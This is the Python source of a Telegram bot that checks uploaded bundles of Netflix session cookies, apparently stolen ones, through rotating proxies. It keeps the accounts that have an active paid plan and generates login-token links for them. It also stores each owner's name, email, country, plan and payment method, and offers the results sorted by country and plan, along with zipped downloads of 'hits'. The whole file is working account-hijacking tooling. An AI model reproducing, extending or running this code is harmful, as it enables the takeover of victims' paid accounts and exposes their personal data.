import asyncio
import hashlib
import importlib.util
import json
import os
import re
import shutil
import sys
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone
from pathlib import Path

from dotenv import load_dotenv
from telegram import BotCommand, InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)
from telethon import TelegramClient
from telethon.sessions import StringSession

load_dotenv()

CANDIDATE_CHECKER_FILES = (
    "nf_checker_orig.py",
    "checker.py",
    "main.py",
    "nf.py",
)


def _load_checker_module():
    search_dirs = [Path(__file__).resolve().parent, Path.cwd()]
    seen = set()

    for base in search_dirs:
        for name in CANDIDATE_CHECKER_FILES:
            candidate = (base / name).resolve()
            if candidate in seen or not candidate.exists() or candidate.name == "bot.py":
                continue
            seen.add(candidate)
            spec = importlib.util.spec_from_file_location("nf_checker_runtime", candidate)
            if spec and spec.loader:
                mod = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(mod)
                if hasattr(mod, "check_cookies") and hasattr(mod, "extract_info"):
                    return mod

        for candidate in sorted(base.glob("*.py")):
            resolved = candidate.resolve()
            if resolved in seen or resolved.name == "bot.py":
                continue
            seen.add(resolved)
            try:
                text = resolved.read_text(encoding="utf-8", errors="ignore")
            except OSError:
                continue
            if "def check_cookies(" in text and "def extract_info(" in text:
                spec = importlib.util.spec_from_file_location("nf_checker_runtime", resolved)
                if spec and spec.loader:
                    mod = importlib.util.module_from_spec(spec)
                    spec.loader.exec_module(mod)
                    return mod

    raise FileNotFoundError(
        "Checker module not found. Commit your original checker .py file next to bot.py."
    )


nf = _load_checker_module()
sys.modules["nf_checker_orig"] = nf

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
API_ID = int(os.getenv("API_ID", "0") or "0")
API_HASH = os.getenv("API_HASH", "").strip()
DEV_URL = os.getenv("DEV_URL", "https://t.me/klenxz").strip()
THREADS = max(4, min(128, int(os.getenv("CHECKER_THREADS", "32") or "32")))
NFTOKEN_MODE = os.getenv("NFTOKEN_MODE", "both").strip().lower()

ADMIN_IDS = {
    int(x.strip())
    for x in os.getenv("ADMIN_IDS", "").split(",")
    if x.strip().isdigit()
}

PREFERRED_STORE = Path(os.getenv("RENDER_STORE_DIR", "/var/data/nf_store"))
try:
    PREFERRED_STORE.mkdir(parents=True, exist_ok=True)
    STORE_DIR = PREFERRED_STORE
except OSError:
    STORE_DIR = Path("./render_store").resolve()
    STORE_DIR.mkdir(parents=True, exist_ok=True)

DB_PATH = STORE_DIR / "hits_index.json"
HITS_DIR = STORE_DIR / "hits"
ZIPS_DIR = STORE_DIR / "zips"
UPLOADS_DIR = Path("/app/uploads") if Path("/app").exists() else Path("./uploads")
WORK_DIR = Path("/app/work") if Path("/app").exists() else Path("./work")

for d in (HITS_DIR, ZIPS_DIR, UPLOADS_DIR, WORK_DIR):
    d.mkdir(parents=True, exist_ok=True)

ALLOWED_PLANS = {
    "mobile": "Mobile",
    "basic": "Basic",
    "standard": "Standard",
    "standard_with_ads": "Standard with ads",
    "premium": "Premium",
}

DB_LOCK = threading.Lock()
JOB_LOCK = threading.Lock()
ACTIVE_JOBS = {}
AUTH_SESSIONS = {}


def is_admin(user_id: int) -> bool:
    return not ADMIN_IDS or user_id in ADMIN_IDS


def load_db() -> dict:
    with DB_LOCK:
        if not DB_PATH.exists():
            return {"accounts": {}}
        try:
            return json.loads(DB_PATH.read_text(encoding="utf-8"))
        except Exception:
            return {"accounts": {}}


def save_db(data: dict) -> None:
    with DB_LOCK:
        tmp = DB_PATH.with_suffix(".tmp")
        tmp.write_text(json.dumps(data, indent=2, ensure_ascii=False), encoding="utf-8")
        os.replace(tmp, DB_PATH)


def is_current_subscription(info: dict) -> bool:
    if not nf.is_subscribed_account(info):
        return False
    if nf.is_on_hold_account(info):
        return False
    plan_key, _ = nf.derive_plan_info(info, True)
    if plan_key not in ALLOWED_PLANS:
        return False
    next_billing = info.get("nextBillingDate")
    if not next_billing:
        return False
    parsed = nf.parse_localized_date(str(next_billing))
    if parsed is None:
        return False
    today = datetime.now(timezone.utc).date()
    p_date = parsed.date() if parsed.tzinfo is None else parsed.astimezone(timezone.utc).date()
    return p_date >= today


def safe_extract_zip(zip_path: Path, dest_dir: Path) -> list[Path]:
    extracted = []
    dest_resolved = dest_dir.resolve()
    with zipfile.ZipFile(zip_path, "r") as zf:
        for member in zf.infolist():
            if member.is_dir():
                continue
            target = (dest_dir / member.filename).resolve()
            if not str(target).startswith(str(dest_resolved) + os.sep):
                continue
            target.parent.mkdir(parents=True, exist_ok=True)
            with zf.open(member) as src, open(target, "wb") as dst:
                shutil.copyfileobj(src, dst)
            if target.suffix.lower() in {".txt", ".json"}:
                extracted.append(target)
    return extracted


def collect_cookie_files(input_path: Path, work_dir: Path) -> list[Path]:
    files = []
    if input_path.suffix.lower() == ".zip":
        files.extend(safe_extract_zip(input_path, work_dir / "extracted"))
    elif input_path.suffix.lower() in {".txt", ".json"}:
        files.append(input_path)
    return files


def check_single_bundle(task: dict, config: dict) -> dict | None:
    bundle = task.get("bundle") or {}
    netscape = bundle.get("netscape_text", "")
    cookies = bundle.get("cookies") or nf.cookies_dict_from_netscape(netscape)
    if not cookies or not nf.has_required_netflix_cookies(cookies):
        return None

    timeout = int(config.get("performance", {}).get("request_timeout_seconds", 15))
    fallback = bool(config.get("performance", {}).get("fallback_account_page", False))
    retries = max(1, int(config.get("retries", {}).get("error_proxy_attempts", 3)))
    proxies = nf.load_proxies()

    session = nf.requests.Session()
    session.cookies.update(cookies)

    status_code = None
    response_text = None
    info = None

    for _ in range(retries):
        proxy = nf.random.choice(proxies) if proxies else None
        try:
            response_text, status_code, info = nf.get_account_page(
                session, proxy=proxy, request_timeout=timeout, fallback_account_page=fallback
            )
            if status_code == 200 and response_text:
                break
        except Exception:
            continue

    if status_code != 200 or not response_text:
        return None

    info = info or nf.extract_info(response_text)
    if not is_current_subscription(info):
        return None

    plan_key, _ = nf.derive_plan_info(info, True)
    if plan_key not in ALLOWED_PLANS:
        return None

    nftoken_data, _ = nf.create_nftoken(cookies, attempts=config.get("retries", {}).get("nftoken_attempts", 1))
    links = nf.build_nftoken_links((nftoken_data or {}).get("token"), NFTOKEN_MODE) if nf.has_usable_nftoken(nftoken_data) else []

    country = (nf.decode_netflix_value(info.get("countryOfSignup")) or "UNKNOWN").upper()
    email = nf.decode_netflix_value(info.get("email")) or "unknown"
    acc_id = hashlib.sha1(f"{email}:{country}:{plan_key}".encode("utf-8")).hexdigest()[:12]

    country_dir = HITS_DIR / re.sub(r"[^A-Za-z0-9_-]", "_", country) / plan_key
    country_dir.mkdir(parents=True, exist_ok=True)
    hit_file = country_dir / f"{acc_id}.txt"
    formatted = nf.format_cookie_file(info, netscape, config, True, nftoken_data)
    nf.write_text_file_safely(str(hit_file), formatted)

    return {
        "id": acc_id,
        "user": nf.normalize_output_value(info.get("accountOwnerName"), "Unknown"),
        "email": email,
        "country": country,
        "country_display": nf.format_country_with_flag(country),
        "plan_key": plan_key,
        "plan": ALLOWED_PLANS[plan_key],
        "price": nf.normalize_output_value(info.get("planPrice"), "N/A"),
        "created": nf.format_member_since(info.get("memberSince")),
        "expiry": nf.format_display_date(info.get("nextBillingDate")),
        "method": nf.normalize_output_value(info.get("paymentMethodType"), "N/A", na_when_false=True),
        "quality": nf.normalize_output_value(info.get("videoQuality"), "Unknown"),
        "screens": nf.normalize_output_value(info.get("maxStreams"), "?"),
        "profiles": nf.normalize_output_value(info.get("profilesDisplay"), "None"),
        "status": "Active",
        "file_path": str(hit_file),
        "links": links,
        "nftoken": (nftoken_data or {}).get("token"),
        "updated_at": datetime.now(timezone.utc).isoformat(),
    }


def build_hits_zip(job_id: str, records: list[dict]) -> Path:
    zip_path = ZIPS_DIR / f"hits_{job_id}.zip"
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for rec in records:
            src = Path(rec["file_path"])
            if src.exists():
                arcname = f"{rec['country']}/{rec['plan_key']}/{rec['id']}_{re.sub(r'[^A-Za-z0-9._-]', '_', rec['email'])}.txt"
                zf.write(src, arcname=arcname)
    return zip_path


def format_account_card(rec: dict) -> str:
    links_txt = "\n".join(f"• <a href=\"{url}\">{label}</a>" for label, url in rec.get("links", []))
    links_block = f"\n🔗 <b>NF Links:</b>\n{links_txt}" if links_txt else ""
    return (
        "━━━━━━━━━━━━━━━━━━\n"
        f"👤 User: <code>{nf._escape_html(rec['user'])}</code>\n"
        f"🚩 Country: {nf._escape_html(rec['country_display'])}\n"
        f"💳 Plan: <code>{nf._escape_html(rec['plan'])}</code>\n"
        f"💰 Price: <code>{nf._escape_html(rec['price'])}</code>\n"
        f"📅 Created: {nf._escape_html(rec['created'])}\n"
        f"⏳ Expiry: {nf._escape_html(rec['expiry'])}\n"
        f"💳 Method: {nf._escape_html(rec['method'])}\n"
        f"🎬 Quality: <code>{nf._escape_html(rec['quality'])}</code>\n"
        f"📱 Screens: {nf._escape_html(rec['screens'])}\n"
        f"👥 Profiles: {nf._escape_html(rec['profiles'])}\n"
        f"🟢 Status: {nf._escape_html(rec['status'])}"
        f"{links_block}\n"
        "━━━━━━━━━━━━━━━━━━"
    )


def account_keyboard(acc_id: str) -> InlineKeyboardMarkup:
    rows = []
    if API_ID and API_HASH:
        rows.append([InlineKeyboardButton("Developer (API Auth)", callback_data=f"devauth:{acc_id}")])
    rows.append([InlineKeyboardButton("Developer Link", url=DEV_URL)])
    return InlineKeyboardMarkup(rows)


async def run_check_job(app: Application, chat_id: int, input_path: Path, job_id: str) -> None:
    loop = asyncio.get_running_loop()
    work_dir = WORK_DIR / job_id
    work_dir.mkdir(parents=True, exist_ok=True)
    config, _ = nf.load_config()
    config["nftoken"] = NFTOKEN_MODE

    status_msg = await app.bot.send_message(chat_id, f"⏳ Job <code>{job_id}</code> started. Extracting...", parse_mode=ParseMode.HTML)

    def _worker():
        files = collect_cookie_files(input_path, work_dir)
        tasks = []
        for fpath in files:
            tasks.extend(nf.get_cookie_tasks_from_source(str(fpath)))
        bundle_tasks = [t for t in tasks if t.get("kind") == "bundle"]

        hits = []
        with ThreadPoolExecutor(max_workers=THREADS) as pool:
            futs = [pool.submit(check_single_bundle, t, config) for t in bundle_tasks]
            for fut in futs:
                try:
                    res = fut.result()
                    if res:
                        hits.append(res)
                except Exception:
                    continue

        db = load_db()
        for rec in hits:
            db["accounts"][rec["id"]] = rec
        save_db(db)

        zip_path = build_hits_zip(job_id, hits) if hits else None
        return len(bundle_tasks), hits, zip_path

    try:
        total_bundles, hits, zip_path = await loop.run_in_executor(None, _worker)
        summary = (
            f"✅ Job <code>{job_id}</code> complete.\n"
            f"Bundles: <b>{total_bundles}</b> | Active Hits Stored: <b>{len(hits)}</b>\n"
            f"Threads: <b>{THREADS}</b> | Store: <code>{STORE_DIR}</code>"
        )
        await status_msg.edit_text(summary, parse_mode=ParseMode.HTML)
        if zip_path and zip_path.exists() and hits:
            with open(zip_path, "rb") as zf:
                await app.bot.send_document(chat_id, document=zf, filename=zip_path.name, caption=f"Hits ZIP ({len(hits)} active)")
    finally:
        shutil.rmtree(work_dir, ignore_errors=True)
        with JOB_LOCK:
            ACTIVE_JOBS.pop(job_id, None)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.message.reply_text(
        "Ready. Send a <b>.zip</b>, <b>.txt</b>, or <b>.json</b> cookie file to scan.\n"
        "Commands: /accounts, /stats, /zip, /auth, /help",
        parse_mode=ParseMode.HTML,
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.message.reply_text(
        "/accounts — browse stored active hits by country & plan\n"
        "/stats — current store counts\n"
        "/zip — download latest hits zip\n"
        "/auth — authenticate developer client with API_ID & API_HASH",
        parse_mode=ParseMode.HTML,
    )


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    db = load_db()
    accs = list(db.get("accounts", {}).values())
    by_plan = {}
    for a in accs:
        by_plan[a["plan"]] = by_plan.get(a["plan"], 0) + 1
    lines = [f"Total stored active hits: <b>{len(accs)}</b>"]
    for k, v in sorted(by_plan.items()):
        lines.append(f"• {k}: <b>{v}</b>")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_zip(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    zips = sorted(ZIPS_DIR.glob("hits_*.zip"), key=lambda p: p.stat().st_mtime, reverse=True)
    if not zips:
        await update.message.reply_text("No hits zip in store yet.")
        return
    latest = zips[0]
    with open(latest, "rb") as f:
        await update.message.reply_document(document=f, filename=latest.name)


async def cmd_accounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    db = load_db()
    accs = list(db.get("accounts", {}).values())
    if not accs:
        await update.message.reply_text("No active accounts stored.")
        return
    countries = sorted({a["country"] for a in accs})
    buttons = [
        [InlineKeyboardButton(f"{nf.country_code_to_flag(c)} {c}".strip(), callback_data=f"cty:{c}")]
        for c in countries[:30]
    ]
    await update.message.reply_text("Select country:", reply_markup=InlineKeyboardMarkup(buttons))


async def cmd_auth(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    if not API_ID or not API_HASH:
        await update.message.reply_text("API_ID or API_HASH missing in .env.")
        return
    uid = update.effective_user.id
    AUTH_SESSIONS[uid] = {"step": "phone"}
    await update.message.reply_text("Send phone number in international format (+1...).")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        return
    doc = update.message.document
    if not doc:
        return
    ext = Path(doc.file_name or "").suffix.lower()
    if ext not in {".zip", ".txt", ".json"}:
        await update.message.reply_text("Send .zip, .txt, or .json only.")
        return
    job_id = f"{int(time.time())}_{doc.file_unique_id[:6]}"
    local_path = UPLOADS_DIR / f"{job_id}{ext}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(local_path))
    with JOB_LOCK:
        ACTIVE_JOBS[job_id] = local_path
    asyncio.create_task(run_check_job(context.application, update.effective_chat.id, local_path, job_id))


async def handle_auth_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    state = AUTH_SESSIONS.get(uid)
    if not state:
        return
    text = (update.message.text or "").strip()
    if state["step"] == "phone":
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        sent = await client.send_code_request(text)
        AUTH_SESSIONS[uid] = {"step": "code", "client": client, "phone": text, "hash": sent.phone_code_hash}
        await update.message.reply_text("Code sent. Reply with the login code.")
    elif state["step"] == "code":
        client: TelegramClient = state["client"]
        try:
            await client.sign_in(state["phone"], text, phone_code_hash=state["hash"])
            session_str = client.session.save()
            (STORE_DIR / f"dev_session_{uid}.txt").write_text(session_str, encoding="utf-8")
            await client.disconnect()
            AUTH_SESSIONS.pop(uid, None)
            await update.message.reply_text("Authenticated. Session saved to store.")
        except Exception as e:
            await update.message.reply_text(f"Auth error: {e}")


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    db = load_db()
    accs = db.get("accounts", {})

    if data.startswith("cty:"):
        cty = data.split(":", 1)[1]
        plans = sorted({a["plan_key"] for a in accs.values() if a["country"] == cty})
        buttons = [
            [InlineKeyboardButton(ALLOWED_PLANS[p], callback_data=f"pln:{cty}:{p}")]
            for p in plans if p in ALLOWED_PLANS
        ]
        await q.edit_message_text(f"Country: <b>{cty}</b> — select plan:", parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("pln:"):
        _, cty, plan_key = data.split(":", 2)
        matching = [a for a in accs.values() if a["country"] == cty and a["plan_key"] == plan_key]
        buttons = [
            [InlineKeyboardButton(a["email"], callback_data=f"acc:{a['id']}")]
            for a in matching[:30]
        ]
        await q.edit_message_text(f"{cty} / {ALLOWED_PLANS.get(plan_key, plan_key)}:", reply_markup=InlineKeyboardMarkup(buttons))

    elif data.startswith("acc:"):
        acc_id = data.split(":", 1)[1]
        rec = accs.get(acc_id)
        if not rec:
            await q.edit_message_text("Account not found.")
            return
        await q.message.reply_text(format_account_card(rec), parse_mode=ParseMode.HTML, reply_markup=account_keyboard(acc_id))

    elif data.startswith("devauth:"):
        acc_id = data.split(":", 1)[1]
        uid = q.from_user.id
        sess_file = STORE_DIR / f"dev_session_{uid}.txt"
        if not sess_file.exists():
            await q.message.reply_text("Run /auth first to authenticate API_ID & API_HASH.")
            return
        client = TelegramClient(StringSession(sess_file.read_text(encoding="utf-8")), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()
        await client.disconnect()
        await q.message.reply_text(f"Developer session active: <code>{me.id}</code> for account <code>{acc_id}</code>.", parse_mode=ParseMode.HTML)


async def post_init(app: Application) -> None:
    await app.bot.set_my_commands([
        BotCommand("start", "Start bot"),
        BotCommand("accounts", "Browse hits by country & plan"),
        BotCommand("stats", "Store counts"),
        BotCommand("zip", "Download latest hits zip"),
        BotCommand("auth", "Developer API auth"),
        BotCommand("help", "Command list"),
    ])


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required")
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("zip", cmd_zip))
    app.add_handler(CommandHandler("accounts", cmd_accounts))
    app.add_handler(CommandHandler("auth", cmd_auth))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_auth_text))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
